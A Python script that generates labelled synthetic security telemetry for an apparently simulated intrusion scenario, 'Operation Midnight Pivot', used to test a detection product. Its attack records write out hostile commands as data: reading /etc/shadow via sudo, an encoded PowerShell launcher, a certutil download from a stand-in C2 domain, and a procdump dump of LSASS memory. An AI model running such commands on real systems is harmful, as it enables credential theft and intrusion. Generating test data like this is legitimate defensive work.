#!/usr/bin/env python3
"""
Deterministic synthetic telemetry generator for SentinelX showcase scenario:
'Operation Midnight Pivot' (SIMULATION).

Uses strictly safe RFC 5737 documentation IPs (192.0.2.x, 198.51.100.x, 203.0.113.x),
RFC 1918 corporate LAN IPs (10.24.x.x), and RFC 2606 .example domains.
"""
from datetime import datetime, timedelta, timezone
import json
from pathlib import Path
import random

OUT_DIR = Path(__file__).resolve().parents[1] / "data" / "scenarios" / "operation_midnight_pivot"
OUT_DIR.mkdir(parents=True, exist_ok=True)


def generate() -> None:
    rng = random.Random(20261216)
    base_time = datetime(2026, 12, 15, 8, 0, 0, tzinfo=timezone.utc)

    linux_lines: list[str] = []
    sysmon_events: list[dict] = []
    suricata_events: list[dict] = []
    zeek_events: list[dict] = []

    benign_hosts = ["bastion-lnx-01", "app-srv-02", "db-prod-01"]
    benign_users = ["alice", "bob", "charlie", "deploy_ci", "ops_admin"]
    benign_ips = ["10.24.10.11", "10.24.10.12", "10.24.10.15", "10.24.10.20", "10.24.10.25"]
    benign_domains = [
        "api.corp-internal.example",
        "updates.ubuntu-mirror.example",
        "git.engineering.example",
        "metrics.monitoring.example",
        "docs.company-wiki.example",
    ]
    benign_procs = [
        ("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\System32\\services.exe", "svchost.exe -k netsvcs"),
        ("C:\\Program Files\\Google\\Chrome\\chrome.exe", "C:\\Windows\\explorer.exe", "chrome.exe --profile-directory=Default"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Windows\\explorer.exe", "powershell.exe -Command Get-Date"),
        ("C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\explorer.exe", "cmd.exe /c dir C:\\Users\\Public"),
    ]

    # 1. Generate realistic benign daytime baseline (08:00 - 18:00 UTC) across 20+ time windows
    for step in range(90):
        t = base_time + timedelta(minutes=step * 7, seconds=rng.randint(0, 50))
        host = rng.choice(benign_hosts)
        user = rng.choice(benign_users)
        sip = rng.choice(benign_ips)
        dip = f"10.24.20.{rng.randint(10, 40)}"
        dom = rng.choice(benign_domains)

        if step % 3 == 0:
            linux_lines.append(
                f"{t.isoformat()} {host} sshd[{2000+step}]: Accepted publickey for {user} from {sip} port {40000+step} ssh2 #gt=benign"
            )
        if step % 9 == 0:
            linux_lines.append(
                f"{t.isoformat()} {host} sudo[{3000+step}]: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/systemctl status nginx #gt=benign"
            )
        if step % 15 == 0:
            # Occasional normal typo (1 failed login — must NOT trigger brute-force threshold!)
            linux_lines.append(
                f"{t.isoformat()} {host} sshd[{2500+step}]: Failed password for {user} from {sip} port {41000+step} ssh2 #gt=benign"
            )

        if step % 2 == 0:
            img, pimg, cmd = rng.choice(benign_procs)
            sysmon_events.append(
                {
                    "EventID": 1,
                    "UtcTime": t.isoformat(),
                    "Computer": f"win-ws-0{(step % 4) + 1}",
                    "User": f"CORP\\{user}",
                    "Image": img,
                    "ParentImage": pimg,
                    "ProcessId": 4000 + step,
                    "CommandLine": cmd,
                    "Hashes": "SHA256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                    "_ground_truth": "benign",
                }
            )

        if step % 2 == 1:
            suricata_events.append(
                {
                    "timestamp": t.isoformat(),
                    "event_type": "dns",
                    "src_ip": sip,
                    "src_port": 50000 + step,
                    "dest_ip": "10.24.0.53",
                    "dest_port": 53,
                    "proto": "UDP",
                    "dns": {"rrname": dom, "rrtype": "A"},
                    "_ground_truth": "benign",
                }
            )

        zeek_events.append(
            {
                "ts": t.timestamp(),
                "_path": "conn",
                "id.orig_h": sip,
                "id.orig_p": 51000 + step,
                "id.resp_h": dip,
                "id.resp_p": rng.choice([443, 80, 5432, 22]),
                "proto": "tcp",
                "orig_bytes": rng.randint(800, 12000),
                "resp_bytes": rng.randint(4000, 45000),
                "conn_state": "SF",
                "_ground_truth": "benign",
            }
        )

    # 2. Malformed lines (explicitly test parser fault tolerance)
    linux_lines.append("CORRUPTED_SYSLOG_LINE_WITHOUT_HEADER_OR_TIMESTAMP")
    sysmon_events.append({"IncompleteRecord": True})  # missing EventID

    # 3. SIMULATED MULTI-STAGE INTRUSION: "Operation Midnight Pivot" (02:10 - 02:45 UTC next day)
    attack_t0 = datetime(2026, 12, 16, 2, 10, 0, tzinfo=timezone.utc)
    attacker_ip = "198.51.100.77"
    c2_ip = "203.0.113.42"
    c2_domain = "c2-sync.malicious-sim.example"
    payload_sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"

    # Stage 1: SSH Brute Force against bastion-lnx-01 (8 failures in 40 seconds -> succeeds)
    for i in range(8):
        t = attack_t0 + timedelta(seconds=i * 5)
        target_u = "root" if i < 4 else "ops_admin"
        linux_lines.append(
            f"{t.isoformat()} bastion-lnx-01 sshd[{9100+i}]: Failed password for {target_u} from {attacker_ip} port {55100+i} ssh2 #gt=malicious"
        )
    # Successful breach + privilege escalation + persistence account creation
    t_login = attack_t0 + timedelta(seconds=48)
    linux_lines.append(
        f"{t_login.isoformat()} bastion-lnx-01 sshd[9120]: Accepted password for ops_admin from {attacker_ip} port 55199 ssh2 #gt=malicious"
    )
    linux_lines.append(
        f"{(t_login + timedelta(seconds=35)).isoformat()} bastion-lnx-01 sudo[9125]: ops_admin : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c 'cat /etc/shadow' #gt=malicious"
    )
    linux_lines.append(
        f"{(t_login + timedelta(seconds=65)).isoformat()} bastion-lnx-01 useradd[9130]: new user: name=svc_backup_tmp, UID=1099, GID=1099, home=/home/svc_backup_tmp, shell=/bin/bash #gt=malicious"
    )

    # Stage 2: Lateral movement to Windows workstation win-fin-ws04 + encoded PowerShell + certutil download + LSASS access
    t_win = attack_t0 + timedelta(minutes=6)
    sysmon_events.extend(
        [
            {
                "EventID": 1,
                "UtcTime": t_win.isoformat(),
                "Computer": "win-fin-ws04",
                "User": "CORP\\ops_admin",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                "ProcessId": 8840,
                "CommandLine": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
                "Hashes": f"SHA256={payload_sha256}",
                "_ground_truth": "malicious",
            },
            {
                "EventID": 1,
                "UtcTime": (t_win + timedelta(seconds=25)).isoformat(),
                "Computer": "win-fin-ws04",
                "User": "CORP\\ops_admin",
                "Image": "C:\\Windows\\System32\\certutil.exe",
                "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ProcessId": 8855,
                "CommandLine": f"certutil.exe -urlcache -split -f http://{c2_domain}/stage/update.bin C:\\Users\\Public\\update.bin",
                "Hashes": f"SHA256={payload_sha256}",
                "_ground_truth": "malicious",
            },
            {
                "EventID": 10,
                "UtcTime": (t_win + timedelta(seconds=70)).isoformat(),
                "Computer": "win-fin-ws04",
                "User": "CORP\\ops_admin",
                "SourceImage": "C:\\Users\\Public\\procdump64.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "SourceProcessId": 8902,
                "GrantedAccess": "0x1010",
                "CommandLine": "procdump64.exe -ma lsass.exe lsass.dmp",
                "_ground_truth": "malicious",
            },
            {
                "EventID": 3,
                "UtcTime": (t_win + timedelta(seconds=95)).isoformat(),
                "Computer": "win-fin-ws04",
                "User": "CORP\\ops_admin",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ProcessId": 8840,
                "SourceIp": "10.24.10.44",
                "SourcePort": 49812,
                "DestinationIp": c2_ip,
                "DestinationPort": 4444,
                "Protocol": "tcp",
                "_ground_truth": "malicious",
            },
            {
                "EventID": 22,
                "UtcTime": (t_win + timedelta(seconds=105)).isoformat(),
                "Computer": "win-fin-ws04",
                "User": "CORP\\ops_admin",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ProcessId": 8840,
                "QueryName": c2_domain,
                "_ground_truth": "malicious",
            },
        ]
    )

    # Stage 3: Suricata IDS Alerts, HTTP Staging & Suspicious DNS Tunneling Queries
    t_net = attack_t0 + timedelta(minutes=8)
    suricata_events.extend(
        [
            {
                "timestamp": t_net.isoformat(),
                "event_type": "alert",
                "host": "suricata-perimeter-01",
                "src_ip": "10.24.10.44",
                "src_port": 49812,
                "dest_ip": c2_ip,
                "dest_port": 4444,
                "proto": "TCP",
                "alert": {
                    "signature_id": 2024991,
                    "signature": "ET MALWARE Simulated Cobalt/C2 Beacon Activity on Non-Standard Port",
                    "severity": 1,
                },
                "_ground_truth": "malicious",
            },
            {
                "timestamp": (t_net + timedelta(seconds=12)).isoformat(),
                "event_type": "http",
                "host": "suricata-perimeter-01",
                "src_ip": "10.24.10.44",
                "src_port": 49815,
                "dest_ip": c2_ip,
                "dest_port": 80,
                "proto": "TCP",
                "http": {
                    "hostname": c2_domain,
                    "url": "/stage/update.bin",
                    "http_method": "GET",
                },
                "_ground_truth": "malicious",
            },
        ]
    )
    # High-entropy DNS tunneling queries (6 long subdomain queries)
    for j in range(6):
        t_dns = t_net + timedelta(seconds=30 + j * 8)
        sub = f"a9f4c2e18b7d60f3e2a19c8d7b6a5f4{j}.{c2_domain}"
        zeek_events.append(
            {
                "ts": t_dns.timestamp(),
                "_path": "dns",
                "id.orig_h": "10.24.10.44",
                "id.orig_p": 53100 + j,
                "id.resp_h": "10.24.0.53",
                "id.resp_p": 53,
                "proto": "udp",
                "query": sub,
                "rcode_name": "NXDOMAIN" if j % 2 == 0 else "NOERROR",
                "_ground_truth": "malicious",
            }
        )

    # Stage 4: Large outbound exfiltration flow to C2 IP (Zeek conn)
    t_exfil = attack_t0 + timedelta(minutes=12)
    zeek_events.append(
        {
            "ts": t_exfil.timestamp(),
            "_path": "conn",
            "id.orig_h": "10.24.10.44",
            "id.orig_p": 49901,
            "id.resp_h": c2_ip,
            "id.resp_p": 4444,
            "proto": "tcp",
            "orig_bytes": 18500000,  # ~18.5 MB outbound
            "resp_bytes": 4200,
            "conn_state": "SF",
            "_ground_truth": "malicious",
        }
    )

    # Stage 5: Subtle off-hours volumetric anomaly on port 443 (NO static signature match — tests ML value!)
    t_stealth = datetime(2026, 12, 16, 3, 20, 0, tzinfo=timezone.utc)
    for k in range(5):
        zeek_events.append(
            {
                "ts": (t_stealth + timedelta(seconds=k * 45)).timestamp(),
                "_path": "conn",
                "id.orig_h": "10.24.10.88",
                "id.orig_p": 58200 + k,
                "id.resp_h": "192.0.2.99",
                "id.resp_p": 443,
                "proto": "tcp",
                "orig_bytes": 4200000,  # 4.2 MB each over standard 443 at 03:20 UTC
                "resp_bytes": 1800,
                "conn_state": "SF",
                "_ground_truth": "malicious",
            }
        )

    (OUT_DIR / "linux_auth.log").write_text("\n".join(linux_lines) + "\n", encoding="utf-8")
    (OUT_DIR / "sysmon_events.json").write_text(json.dumps(sysmon_events, indent=2), encoding="utf-8")
    (OUT_DIR / "suricata_eve.json").write_text(json.dumps(suricata_events, indent=2), encoding="utf-8")
    (OUT_DIR / "zeek_conn_dns.json").write_text(json.dumps(zeek_events, indent=2), encoding="utf-8")

    manifest = {
        "scenario_id": "operation_midnight_pivot",
        "title": "Operation Midnight Pivot (Synthetic SOC Simulation)",
        "is_simulated": True,
        "safety_notice": "100% synthetic telemetry using RFC 5737 documentation IPs and RFC 2606 .example domains.",
        "stages": [
            "1. External SSH brute-force attack from 198.51.100.77 against bastion-lnx-01 (T1110.001)",
            "2. Compromised ops_admin login, root sudo /etc/shadow access & backdoor account creation (T1548.003, T1136.001)",
            "3. Lateral pivot to win-fin-ws04 with encoded PowerShell, certutil ingress transfer & LSASS memory dump (T1059.001, T1105, T1003.001)",
            "4. Non-standard port 4444 C2 beacon & high-entropy DNS tunneling to c2-sync.malicious-sim.example (T1571, T1071.004)",
            "5. High-volume outbound exfiltration (~18.5 MB) plus a stealthy off-hours port-443 egress anomaly for ML evaluation (T1041)",
        ],
        "counts": {
            "linux_auth_lines": len(linux_lines),
            "sysmon_records": len(sysmon_events),
            "suricata_records": len(suricata_events),
            "zeek_records": len(zeek_events),
        },
    }
    (OUT_DIR / "scenario_manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    print("Generated Operation Midnight Pivot telemetry:", manifest["counts"])


if __name__ == "__main__":
    generate()
